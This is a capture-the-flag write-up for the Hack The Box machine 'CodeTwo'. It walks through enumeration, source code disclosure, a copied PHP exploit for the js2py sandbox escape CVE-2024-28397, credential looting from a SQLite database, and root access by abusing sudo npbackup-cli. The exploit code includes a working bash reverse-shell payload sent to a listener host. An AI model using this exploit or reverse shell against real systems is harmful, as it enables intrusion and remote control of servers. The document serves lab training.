# CodeTwo HTB Writeup  

**Difficulty:** Easy  
**Release Date:** August 16, 2025  
**Author’s Note:** This machine is similar to *Code* (released in April 2025). Initial foothold and privilege escalation required research, but connecting the dots — especially leveraging the backup utility — made it an enjoyable challenge.  

---

## 🛠 Initial Foothold: Pwning the User  

I spawned the machine and obtained its IP address. The first step was scanning with **nmap**.  

### 🔎 Nmap Scan  

```bash
└─$ nmap -sSVC -Pn -p- 10.10.11.82
Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-23 12:07 EDT
Nmap scan report for codetwo.htb (10.10.11.82)
Host is up (0.011s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 a0:47:b4:0c:69:67:93:3a:f9:b4:5d:b3:2f:bc:9e:23 (RSA)
|   256 7d:44:3f:f1:b1:e2:bb:3d:91:d5:da:58:0f:51:e5:ad (ECDSA)
|_  256 f1:6b:1d:36:18:06:7a:05:3f:07:57:e1:ef:86:b4:85 (ED25519)
8000/tcp open  http    Gunicorn 20.0.4
|_http-title: Welcome to CodeTwo
|_http-server-header: gunicorn/20.0.4
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 25.95 seconds
```

The service at port `8000` looked like the main entry point. I added an entry to `/etc/hosts`:  

```bash
echo "10.10.11.82 codetwo.htb" | sudo tee -a /etc/hosts
```

Visiting `http://codetwo.htb:8000` revealed a **User Registration** and **Login page**. After registering, I logged into `/dashboard`, where I found a **JavaScript sandbox**.  

---

## 🔎 Enumeration  

Before exploring the app’s functionality, I performed subdomain and directory enumeration.  

### Dirsearch  

```bash
└─$ dirsearch -u http://codetwo.htb:8000
...
[12:35:23] 302 -  199B  - /dashboard  ->  /login                           
[12:35:24] 200 -   10KB  - /download                                        
[12:35:30] 200 -  667B  - /login                                           
[12:35:30] 302 -  189B  - /logout  ->  /                                   
[12:35:37] 200 -  651B  - /register                                        
```

📌 **Result:** The `/download` endpoint caught my attention.  

### Gobuster  
Gobuster didn’t reveal useful results, so I shifted focus back to the app.  

---

## 📂 Source Code Disclosure  

The `/download` endpoint downloaded the **entire application** as a ZIP archive.  
Unpacking it revealed:  

- `app.py` (main app logic, with `js2py.disable_pyimport()` applied)  
- `requirements.txt` (listing `js2py==0.74`)  
- `instance/` directory  

From here, I researched vulnerabilities in **js2py** and found:  

> **CVE-2024-28397: js2py allows remote code execution.**  

I discovered an existing **PHP exploit** (not written by me) to leverage this RCE.  

---

## 💣 Exploitation (RCE)  

I set up a **netcat listener**:  

```bash
nc -lvnp 4444
```

Then executed the exploit code (PHP PoC) that I found online:  

```php
<?php
require 'vendor/autoload.php';

class PyloadRCEExploit
{
    private $target;
    private $rport;
    private $targetUri;
    private $listenerIp;
    private $listenerPort;
    private $verbose;

    public function __construct($target, $rport, $targetUri, $listenerIp, $listenerPort, $verbose = false)
    {                                                                                                                                                                                                                                       
        $this->target = $target;                                                                                                                                                                                                            
        $this->rport = (int)$rport;                                                                                                                                                                                                         
        $this->targetUri = $targetUri !== null && strlen($targetUri) ? (strpos($targetUri, '/') === 0 ? $targetUri : "/{$targetUri}") : '/path_vulnerable';                                                                                 
        $this->listenerIp = $listenerIp;                                                                                                                                                                                                    
        $this->listenerPort = (int)$listenerPort;                                                                                                                                                                                           
        $this->verbose = $verbose;                                                                                                                                                                                                          
    }                                                                                                                                                                                                                                       
                                                                                                                                                                                                                                            
    private function colorText($text, $color)                                                                                                                                                                                               
    {                                                                                                                                                                                                                                       
        $colors = [                                                                                                                                                                                                                         
            'red' => "\033[0;31m",                                                                                                                                                                                                          
            'green' => "\033[0;32m",                                                                                                                                                                                                        
            'yellow' => "\033[0;33m",                                                                                                                                                                                                       
            'cyan' => "\033[0;36m",                                                                                                                                                                                                         
            'reset' => "\033[0m"                                                                                                                                                                                                            
        ];                                                                                                                                                                                                                                  
        return isset($colors[$color]) ? $colors[$color] . $text . $colors['reset'] : $text;                                                                                                                                                 
    }

    public function showBanner()
    {
        echo $this->colorText("=======================================\n", 'cyan');
        echo $this->colorText("     Exploit js2py CVE-2024-28397\n", 'cyan');
        echo $this->colorText("=======================================\n", 'cyan');
    }

    public function showUsage()
    {
        $usage = <<<USG
Usage: php {script} -t <target_ip> -l <listener_ip> [-p <target_port>] [-P <target_uri>] [-r <listener_port>] [-v]

Options:
  -t <target_ip>           Target IP (vulnerable server). Required.
  -l <listener_ip>         Listener IP (your IP to receive reverse shell). Required.
  -p <target_port>         Target port (default: 8000).
  -P <target_uri>          Target endpoint URI (default: /path_vulnerable).
  -r <listener_port>       Listener port (default: 4444).
  -v                       Verbose mode (prints HTTP response body).

Example:
  php {script} -t 10.10.10.10 -p 8000 -P /run_code -l 1.2.3.4 -r 4444 -v

USG;
        $usage = str_replace('{script}', basename(__FILE__), $usage);
        echo $this->colorText($usage, 'yellow');
    }

    private function validateIp($ip)
    {
        return filter_var($ip, FILTER_VALIDATE_IP) !== false;
    }

    private function validatePort($port)
    {
        return is_numeric($port) && (int)$port > 0 && (int)$port <= 65535;
    }

    public function run()
    {
        $this->showBanner();

        if (!$this->validateIp($this->target)) {
            echo $this->colorText("[-] Invalid target IP!\n", 'red');
            $this->showUsage();
            exit(1);
        }
        if (!$this->validatePort($this->rport)) {
            echo $this->colorText("[-] Invalid target port!\n", 'red');
            $this->showUsage();
            exit(1);
        }
        if (!$this->validateIp($this->listenerIp)) {
            echo $this->colorText("[-] Invalid listener IP!\n", 'red');
            $this->showUsage();
            exit(1);
        }
        if (!$this->validatePort($this->listenerPort)) {
            echo $this->colorText("[-] Invalid listener port!\n", 'red');
            $this->showUsage();
            exit(1);
        }

        echo $this->colorText("[*] Running exploit against {$this->target}:{$this->rport} (URI: {$this->targetUri})...\n", 'yellow');
        $payload = "bash -c 'bash -i >& /dev/tcp/{$this->listenerIp}/{$this->listenerPort} 0>&1'";
        $this->executeCommand($payload);
        echo $this->colorText("[+] Exploit executed. Check your listener.\n", 'green');
    }

    private function javascriptPayload($cmd)
    {
        $escapedCmd = addslashes($cmd);
        return <<<EOD
let command = "$escapedCmd"
let hacked, bymarve, n11
let getattr, obj

base = '__base__'
getattribute = '__getattribute__'
hacked = Object.getOwnPropertyNames({})
bymarve = hacked[getattribute]
n11 = bymarve("__getattribute__")
obj = n11("__class__")[base]
getattr = obj[getattribute]
sub_class = '__subclasses__';

function findpopen(o) {
    let result;
    for(let i in o[sub_class]()) {
        let item = o[sub_class]()[i]
        if(item.__module__ == "subprocess" && item.__name__ == "Popen") {
            return item
        }
        if(item.__name__ != "type" && (result = findpopen(item))) {
            return result
        }
    }
}

n11 = findpopen(obj)(command, -1, null, -1, -1, -1, null, null, true).communicate()
EOD;
    }

    private function executeCommand($cmd)
    {
        $client = new GuzzleHttp\Client();
        $javascriptPayload = $this->javascriptPayload($cmd);

        try {
            echo $this->colorText("[*] Sending payload...\n", 'yellow');
            $response = $client->post("http://{$this->target}:{$this->rport}{$this->targetUri}", [
                'headers' => [
                    'Host' => "{$this->target}:{$this->rport}",
                    'Content-Type' => 'application/json'
                ],
                'json' => [
                    'code' => $javascriptPayload
                ],
                'timeout' => 10
            ]);

            echo $this->colorText("[+] Status: " . $response->getStatusCode() . "\n", 'green');
            if ($this->verbose) {
                echo $this->colorText("[+] Response body: " . $response->getBody() . "\n", 'green');
            }

        } catch (Exception $e) {
            echo $this->colorText("[-] Error: {$e->getMessage()}\n", 'red');
        }
    }
}

// Parse command line options
$shortopts = "t:p:P:l:r:v";
$options = getopt($shortopts);

$target = isset($options['t']) ? $options['t'] : null;
$rport = isset($options['p']) ? $options['p'] : 8000;
$targetUri = isset($options['P']) ? $options['P'] : '/path_vulnerable';
$listenerIp = isset($options['l']) ? $options['l'] : null;
$listenerPort = isset($options['r']) ? $options['r'] : 4444;
$verbose = isset($options['v']);

if ($target === null || $listenerIp === null) {
    $exp = new PyloadRCEExploit("0.0.0.0", 8000, "/path_vulnerable", "0.0.0.0", 4444, false);
    $exp->showBanner();
    $exp->showUsage();
    exit(1);
}

$exploit = new PyloadRCEExploit($target, $rport, $targetUri, $listenerIp, $listenerPort, $verbose);
$exploit->run();
?>

```

📌 **Result:** I obtained a **reverse shell as `app` user**.  

---

## 📜 Looting Credentials  

Inside `/instance/`, I found `users.db`. Using sqlite3:  

```bash
sqlite3 users.db
sqlite> .tables
users
sqlite> SELECT * FROM users;
```

Obtained password NTLM hash from the databse for user marco.
Dumping credentials revealed:  

```
marco : sweetangelbabylove
```

I used SSH to log in:  

```bash
ssh marco@10.10.11.82
```

🎉 **User flag obtained.**  

---

## 🚀 Privilege Escalation: Pwning Root  

Checking sudo privileges:  

```bash
sudo -l
```

It revealed:  

```
User marco may run the following commands on codetwo:
    (ALL) NOPASSWD: /usr/local/bin/npbackup-cli
```

### npbackup-cli Abuse  

The binary required a configuration file. I created `npbackup.conf`:  

```yaml
conf_version: "3.0"

repositories:
  myroot:
    source_dirs:
      - /home/root/
    target_dir: /tmp/myroot
    backup_type: full
    encryption: none
    compression: none

groups: {}
```

Then ran:  

```bash
sudo npbackup-cli -c /home/marco/npbackup.conf -b -f -s -v --repo-name myroot --repo-group default_group
sudo npbackup-cli -c /home/marco/npbackup.conf --repo-name myroot --repo-group default_group --dump /root/root.txt
```

🎉 **Root flag obtained.**  

---

## 🔚 Conclusion  

This machine required connecting different components:  

- Enumeration leading to **source code disclosure**  
- Exploiting **js2py RCE** for foothold  
- Looting SQLite credentials to pivot  
- Abusing **npbackup-cli** for root  

While privilege escalation took some time due to `npbackup-cli`’s complexity, the box was fun and rewarding.  
